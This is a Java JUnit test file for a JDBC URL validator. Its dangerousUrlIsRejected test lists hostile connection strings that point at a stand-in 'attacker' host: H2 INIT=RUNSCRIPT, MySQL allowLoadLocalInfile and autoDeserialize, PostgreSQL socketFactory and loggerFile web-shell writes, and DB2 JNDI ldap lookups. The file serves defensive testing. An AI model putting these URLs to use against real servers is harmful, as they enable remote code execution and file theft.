package com.varsql.core.sql.util;

import static org.junit.jupiter.api.Assertions.assertDoesNotThrow;
import static org.junit.jupiter.api.Assertions.assertThrows;

import java.util.Map;
import java.util.Properties;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

/**
 * 접속만 해도 파일 접근 / 코드 실행이 되는 JDBC 드라이버 옵션을 막는지 확인한다.
 */
class JdbcUrlValidatorTest {

	@ParameterizedTest
	@ValueSource(strings = {
		"jdbc:h2:mem:test",
		"jdbc:h2:file:F:/varsql/varsql;AUTO_SERVER=TRUE;CACHE_SIZE=131072;",
		"jdbc:mysql://localhost:3306/varsql?useSSL=false&serverTimezone=UTC",
		"jdbc:mariadb://localhost:3306/varsql?initialTimeout=3",
		"jdbc:postgresql://localhost:5432/varsql?ssl=true&sslmode=require",
		"jdbc:oracle:thin:@localhost:1521:XE",
		"jdbc:sqlserver://localhost:1433;databaseName=varsql;encrypt=true",
		"jdbc:cubrid:localhost:33000:demodb:::?charset=utf-8"
	})
	void normalUrlIsAllowed(String url) {
		assertDoesNotThrow(() -> JdbcUrlValidator.validateUrl(url));
	}

	@ParameterizedTest
	@ValueSource(strings = {
		"jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://attacker/evil.sql'",
		"jdbc:h2:mem:test;init = CREATE ALIAS EXEC AS 'x'",
		"jdbc:h2:mem:test%3BINIT%3DRUNSCRIPT FROM 'http://attacker/evil.sql'",
		"jdbc:mysql://attacker:3306/db?allowLoadLocalInfile=true",
		"jdbc:mysql://attacker:3306/db?useSSL=false&autoDeserialize=true",
		"jdbc:postgresql://localhost/db?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://attacker/x.xml",
		"jdbc:postgresql://localhost/db?loggerLevel=DEBUG&loggerFile=../webapps/shell.jsp",
		"jdbc:db2://localhost:50000/db:clientRerouteServerListJNDIName=ldap://attacker/x;"
	})
	void dangerousUrlIsRejected(String url) {
		assertThrows(IllegalArgumentException.class, () -> JdbcUrlValidator.validateUrl(url));
	}

	@Test
	void dangerousConnectionOptionIsRejected() {
		Properties options = new Properties();
		options.setProperty("user", "sa");
		options.setProperty("password", "pw");
		options.setProperty("allowLoadLocalInfile", "true");

		assertThrows(IllegalArgumentException.class, () -> JdbcUrlValidator.validate("jdbc:mysql://localhost/db", options));
	}

	@Test
	void credentialValuesAreNotInspected() {
		Map<String, String> options = Map.of("user", "sa", "password", "ldap://not-an-option", "connectTimeout", "10");

		assertDoesNotThrow(() -> JdbcUrlValidator.validate("jdbc:mysql://localhost/db", options));
	}

	@Test
	void remoteLookupInOptionValueIsRejected() {
		assertThrows(IllegalArgumentException.class, () -> JdbcUrlValidator.validate("jdbc:mysql://localhost/db", Map.of("someOption", "rmi://attacker/x")));
	}
}
